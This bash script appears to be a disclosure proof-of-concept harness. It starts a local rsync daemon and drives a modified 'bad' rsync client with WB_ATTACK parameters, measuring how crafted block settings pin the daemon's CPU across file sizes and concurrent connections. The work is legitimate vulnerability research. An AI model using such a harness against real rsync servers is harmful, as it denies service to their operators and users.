#!/bin/bash
# ---------------------------------------------------------------------------
# Production-build checks: production-build rigour checks for the mitigation-bypass finding.
#
# v1 had two bugs: (a) bare `wait` in the concurrency case also waited on the
# cpuwatch background job (deadlock), and (b) the receiver basis file was not
# reset before each case, so later cases saw an up-to-date file and rsync
# skipped the delta path entirely. Both are fixed here.
#
# The daemon is a STOCK, NON-ASan, -O2 build of rsync 3.5.2. This matters:
# the ASan/UBSan build in the instrumented build amplified the inner hash-chain loop by
# ~40x, so ONLY production numbers may be quoted in a disclosure.
#
# Primary metric: wall clock of the client, whose own CPU is ~0.03s; the rest
# is the daemon's forked connection child pinned at 100% CPU.
# ---------------------------------------------------------------------------
set -u
R=WORK
W=$R/work
P=$R/poc/rsync_r05b2
PRODBIN=$W/rsync-r05-prod/rsync
BAD=$W/rsync-r04-bad/rsync
PORT=8899
EV=$P/evidence.txt

rm -rf "$P"
mkdir -p "$P/pub" "$P/dest" "$P/logs"
: > "$EV"
log(){ echo "$*" | tee -a "$EV"; }

log "=============================================================="
log "PRODUCTION / SCALE / CONCURRENCY  $(date -Iseconds)"
log "=============================================================="
log "$($PRODBIN --version | head -1)"
log "PROD_ASAN_SYMBOLS=$(nm "$PRODBIN" 2>/dev/null | grep -c __asan || true)"

python3 - <<'PY'
p = "WORK/poc/rsync_r05b2"
for name, n in (("64k.bin", 65536), ("256k.bin", 262144), ("1m.bin", 1048576)):
    open(p + "/pub/" + name, "wb").write(b"A" * n)
for i in range(1, 5):
    open(p + "/dest/c%d.bin" % i, "wb").write(b"B" * 65536)
PY
cat > "$P/rsyncd.conf" <<EOF
pid file = $P/rsyncd.pid
port = $PORT
address = 127.0.0.1
use chroot = no
max connections = 16
log file = $P/logs/rsyncd.log
transfer logging = no
[pub]
  path = $P/pub
  read only = yes
  uid = root
  gid = root
EOF

unset ASAN_OPTIONS UBSAN_OPTIONS
"$PRODBIN" --daemon --config="$P/rsyncd.conf" --no-detach > "$P/logs/daemon.log" 2>&1 &
DPID=$!
sleep 2
if ! kill -0 "$DPID" 2>/dev/null; then
    log "DAEMON_FAIL"; cat "$P/logs/daemon.log"; exit 1
fi
log "DAEMON_PID=$DPID (stock -O2, no sanitizer)"
cleanup(){ kill -9 "$DPID" 2>/dev/null; }
trap cleanup EXIT

# Simple sanitizer options: no log_path redirection (v1 used one that pointed
# into another run's directory and made client diagnostics hard to read).
CSAN="detect_leaks=0:abort_on_error=1"
CUBSAN="halt_on_error=0"

reset_dest(){
    python3 - "$1" "$2" <<'PY'
import sys
size = int(sys.argv[2])
open(sys.argv[1], "wb").write(b"B" * size)
PY
}

one_client(){
    LABEL=$1; FILE=$2; COUNT=$3; BL=$4; DEST=$5; SIZE=$6
    reset_dest "$P/dest/$DEST" "$SIZE"
    T0=$(date +%s.%N)
    /usr/bin/time -f 'WALL=%e CLIENT_CPU=%U+%S' -o "$P/logs/$LABEL.time" \
      timeout -k 3 120 env WB_ATTACK=1 WB_COUNT="$COUNT" WB_BLENGTH="$BL" \
        ASAN_OPTIONS="$CSAN" UBSAN_OPTIONS="$CUBSAN" \
        "$BAD" -a --no-W --port="$PORT" \
        "rsync://127.0.0.1/pub/$FILE" "$P/dest/$DEST" \
        > "$P/logs/$LABEL.log" 2>&1
    RC=$?
    T1=$(date +%s.%N)
    EL=$(awk -v a="$T0" -v b="$T1" 'BEGIN{printf "%.2f", b-a}')
    INJ=$(grep -m1 -o 'WB_ATTACK count=[0-9]* blength=[0-9]* s2length=[0-9]*' "$P/logs/$LABEL.log" || echo NO_INJECTION)
    TM=$(cat "$P/logs/$LABEL.time" 2>/dev/null)
    printf '%-32s rc=%-4s wall=%-7s %-34s %s\n' "$LABEL" "$RC" "$EL" "$TM" "$INJ" | tee -a "$EV"
}

log ""
log "=== [1] production A/B (same 64 KiB public file) ==="
one_client P1_bl1_64k    64k.bin 1024 1   d.bin 65536
one_client P1_bl704_64k  64k.bin 1024 704 d.bin 65536

log ""
log "=== [2] scale: file size 4x and 16x ==="
one_client P2_bl1_256k   256k.bin 1024 1 d.bin 262144
one_client P2_bl1_1m     1m.bin   1024 1 d.bin 1048576
one_client P2_bl704_1m   1m.bin   1024 704 d.bin 1048576

log ""
log "=== [3] concurrency: 4 simultaneous downloads, one daemon ==="
for i in 1 2 3 4; do reset_dest "$P/dest/c$i.bin" 65536; done
T0=$(date +%s.%N)
PIDS=""
for i in 1 2 3 4; do
    timeout -k 3 120 env WB_ATTACK=1 WB_COUNT=1024 WB_BLENGTH=1 \
        ASAN_OPTIONS="$CSAN" UBSAN_OPTIONS="$CUBSAN" \
        "$BAD" -a --no-W --port="$PORT" \
        rsync://127.0.0.1/pub/64k.bin "$P/dest/c$i.bin" \
        > "$P/logs/P3_client$i.log" 2>&1 &
    PIDS="$PIDS $!"
done
wait $PIDS
T1=$(date +%s.%N)
EL=$(awk -v a="$T0" -v b="$T1" 'BEGIN{printf "%.2f", b-a}')
log "P3_four_concurrent wall=$EL  (4 x 64 KiB downloads)"
for i in 1 2 3 4; do
    log "  client$i: $(grep -m1 -o 'WB_ATTACK count=[0-9]* blength=[0-9]*' "$P/logs/P3_client$i.log" || echo NO_INJECTION) rc_log_bytes=$(stat -c %s "$P/logs/P3_client$i.log")"
done
log "  rsyncd.log connections during P3:"
grep -c 'building file list' "$P/logs/rsyncd.log" | tee -a "$EV"

log ""
log "=== [4] integrity ==="
log "DAEMON_LOG_ERRORS=$(grep -cE 'ERROR|abort|signal' "$P/logs/daemon.log" || true)"
log "DONE"
